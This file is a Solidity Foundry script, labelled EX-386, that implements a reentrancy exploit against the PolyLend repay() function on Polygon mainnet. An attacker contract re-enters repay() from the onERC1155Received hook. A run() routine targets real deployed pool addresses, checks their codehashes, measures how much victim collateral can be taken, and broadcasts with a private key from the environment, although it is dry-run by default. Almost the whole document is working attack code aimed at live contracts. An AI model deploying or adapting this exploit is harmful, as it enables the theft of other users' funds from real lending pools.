// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// EX-386 Betmoar.fun PolyLend repay() ERC-1155 reentrancy (Polygon chain id 137).
// Read-only / fork-simulated by default. Broadcasting requires run.sh --broadcast,
// CONFIRM_BROADCAST=YES, env PRIVATE_KEY only, and a positive-value victim CTF
// position in a repay-enabled v2-v5 contract (current state has none -> NO-GO).
// No secrets or key-bearing URLs in files.

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envBytes32(string calldata name) external view returns (bytes32);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, bytes32 defaultValue) external view returns (bytes32);
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20 {
    function balanceOf(address who) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}
interface IWCOL is IERC20 {
    function unwrap(address to, uint256 amount) external;
}
interface ICTF {
    function balanceOf(address owner, uint256 id) external view returns (uint256);
    function setApprovalForAll(address operator, bool approved) external;
    function splitPosition(address collateralToken, bytes32 parentCollectionId, bytes32 conditionId, uint256[] calldata partition, uint256 amount) external;
    function redeemPositions(address collateralToken, bytes32 parentCollectionId, bytes32 conditionId, uint256[] calldata indexSets) external;
    function payoutDenominator(bytes32 conditionId) external view returns (uint256);
    function payoutNumerators(bytes32 conditionId, uint256 index) external view returns (uint256);
}
interface IPolyLend {
    function request(uint256 positionId, uint256 collateralAmount, uint256 minimumDuration) external returns (uint256);
    function offer(uint256 requestId, uint256 loanAmount, uint256 rate) external returns (uint256);
    function accept(uint256 offerId) external returns (uint256);
    function repay(uint256 loanId, uint256 repayTimestamp) external;
    function nextLoanId() external view returns (uint256);
}

contract PolyLendAttacker {
    address constant CTF = 0x4D97DCd97eC945f40cF65F87097ACe5EA0476045;
    address constant WCOL = 0x3A3BD7bb9528E159577F7C2e685CC81A765002E2;
    address constant USDC = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address public immutable owner;
    address public immutable pool;
    uint256 public immutable pos;
    bytes32 public immutable cond;
    uint256 public loanId;
    bool public active;
    bool public reenter;
    uint256 public successes;

    constructor(address _owner, address _pool, uint256 _pos, bytes32 _cond) {
        owner = _owner; pool = _pool; pos = _pos; cond = _cond;
    }
    function attack(uint256 c, bool _reenter) external {
        require(msg.sender == owner, "owner");
        reenter = _reenter;
        IERC20(WCOL).approve(CTF, type(uint256).max);
        uint256[] memory part = new uint256[](2);
        part[0] = 1; part[1] = 2;
        ICTF(CTF).splitPosition(WCOL, bytes32(0), cond, part, c);
        ICTF(CTF).setApprovalForAll(pool, true);
        uint256 rq = IPolyLend(pool).request(pos, c, 0);
        uint256 oid = IPolyLend(pool).offer(rq, 0, 1_000_000_000_000_000_001);
        loanId = IPolyLend(pool).accept(oid);
        active = true;
        IPolyLend(pool).repay(loanId, block.timestamp);
        active = false;
    }
    function onERC1155Received(address, address, uint256 id, uint256, bytes calldata) external returns (bytes4) {
        if (active && reenter && id == pos) {
            try IPolyLend(pool).repay(loanId, block.timestamp) { successes++; } catch {}
        }
        return 0xf23a6e61;
    }
    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata) external pure returns (bytes4) {
        return 0xbc197c81;
    }
    function redeemAndUnwrap() external {
        require(msg.sender == owner, "owner");
        uint256[] memory idx = new uint256[](2);
        idx[0] = 1; idx[1] = 2;
        ICTF(CTF).redeemPositions(WCOL, bytes32(0), cond, idx);
        uint256 w = IERC20(WCOL).balanceOf(address(this));
        if (w > 0) IWCOL(WCOL).unwrap(address(this), w);
        IERC20(USDC).transfer(owner, IERC20(USDC).balanceOf(address(this)));
    }
}

contract EX386PolyLend {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CTF = 0x4D97DCd97eC945f40cF65F87097ACe5EA0476045;
    address constant WCOL = 0x3A3BD7bb9528E159577F7C2e685CC81A765002E2;
    address constant V5 = 0x5a7624fBd9Ee6baF806c0C01E90e52025fE9e4Df;
    address constant V4 = 0x7C4F0540706b794da456Dc49fc4E76517E2F1281;
    address constant V3 = 0x4da214E6F0e53d44e6A08D29A67AF0CE0B1f9B7d;
    address constant V2 = 0xe69C6088516cA18094985FC7f15A0162A9ee9e34;
    bytes32 constant EXP_V5 = 0x996abe23aa11396fc27a52fdfadf8aa95cc7bafb3a7ed3c32bc1f1a668de7e9e;
    bytes32 constant EXP_V4 = 0x4aa6e70bcedc246f18e8c666b51166a65680a5a8d837e864e3ea348f3bc0fdd6;
    bytes32 constant EXP_V3 = 0xeb13ea1cae3c482908696317eaf4ca0aaea8dc6d47ba3107c2465c4df9df01c8;
    bytes32 constant EXP_V2 = 0xcc093023117431ee5955cb2c0c1b63f0d107dc1d89c139195505527aab0ee8b7;
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function run() external {
        require(block.chainid == 137, "wrong chain: expected Polygon 137");
        bool dryRun = vm.envOr("DRY_RUN", true);
        string memory poolStr = vm.envOr("TARGET_POOL", "0x7C4F0540706b794da456Dc49fc4E76517E2F1281");
        address pool = _parseAddr(poolStr);
        uint256 positionId = vm.envOr("POSITION_ID", uint256(69236923620077691027083946871148646972011131466059644796654161903044970987404));
        bytes32 conditionId = vm.envOr("CONDITION_ID", bytes32(0xc6485bb7ea46d7bb89beb9c91e7572ecfc72a6273789496f78bc5e989e4d1638));

        bytes32 expected;
        if (pool == V5) expected = EXP_V5;
        else if (pool == V4) expected = EXP_V4;
        else if (pool == V3) expected = EXP_V3;
        else if (pool == V2) expected = EXP_V2;
        else revert("TARGET_POOL must be repay-enabled v2-v5 (not frozen v1)");
        require(pool.codehash == expected, "PolyLend codehash changed");
        require(CTF.codehash == 0xbe524e094025c2a1122ccfbe3264e29fe662d7e0ae518b6926135c814405eceb, "CTF codehash changed");
        require(WCOL.codehash == 0x99c62168488983e6ac023c62a6dca53acc7e8e902849fb72a9b08f29545dc474, "WCOL codehash changed");

        uint256 bal = ICTF(CTF).balanceOf(pool, positionId);
        uint256 den = ICTF(CTF).payoutDenominator(conditionId);
        uint256 num0 = ICTF(CTF).payoutNumerators(conditionId, 0);
        uint256 valueRaw = den == 0 ? 0 : (bal * num0) / den;
        emit log_named_address("target_pool", pool);
        emit log_named_uint("position_id", positionId);
        emit log_named_uint("ctf_balance_pool", bal);
        emit log_named_uint("payout_denominator", den);
        emit log_named_uint("payout_numerator_yes", num0);
        emit log_named_uint("victim_value_raw_usdc6", valueRaw);
        emit log_named_uint("dry_run", dryRun ? 1 : 0);

        if (dryRun) {
            emit log_named_uint("RESULT_DRY_RUN_NO_TX", 1);
            return;
        }
        require(valueRaw > 0, "NO-GO: no positive-value CTF collateral in target");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attackerEoa = vm.addr(pk);
        uint256 c = vm.envOr("COLLATERAL_UNITS", bal / 10);
        if (c == 0) c = 1;
        emit log_named_address("attacker_eoa", attackerEoa);
        emit log_named_uint("collateral_units_c", c);
        vm.startBroadcast(pk);
        PolyLendAttacker attacker = new PolyLendAttacker(attackerEoa, pool, positionId, conditionId);
        attacker.attack(c, true);
        attacker.redeemAndUnwrap();
        vm.stopBroadcast();
        emit log_named_address("attacker_contract", address(attacker));
        emit log_named_uint("nested_successes", attacker.successes());
    }

    function _parseAddr(string memory s) internal pure returns (address a) {
        bytes memory b = bytes(s);
        require(b.length == 42 && b[0] == "0" && b[1] == "x", "bad address");
        uint160 v = 0;
        for (uint256 i = 2; i < 42; i++) {
            v = v * 16 + _hexVal(uint8(b[i]));
        }
        a = address(v);
    }
    function _hexVal(uint8 c) internal pure returns (uint8) {
        if (c >= 48 && c <= 57) return c - 48;
        if (c >= 65 && c <= 70) return c - 55;
        if (c >= 97 && c <= 102) return c - 87;
        revert("bad hex");
    }
}
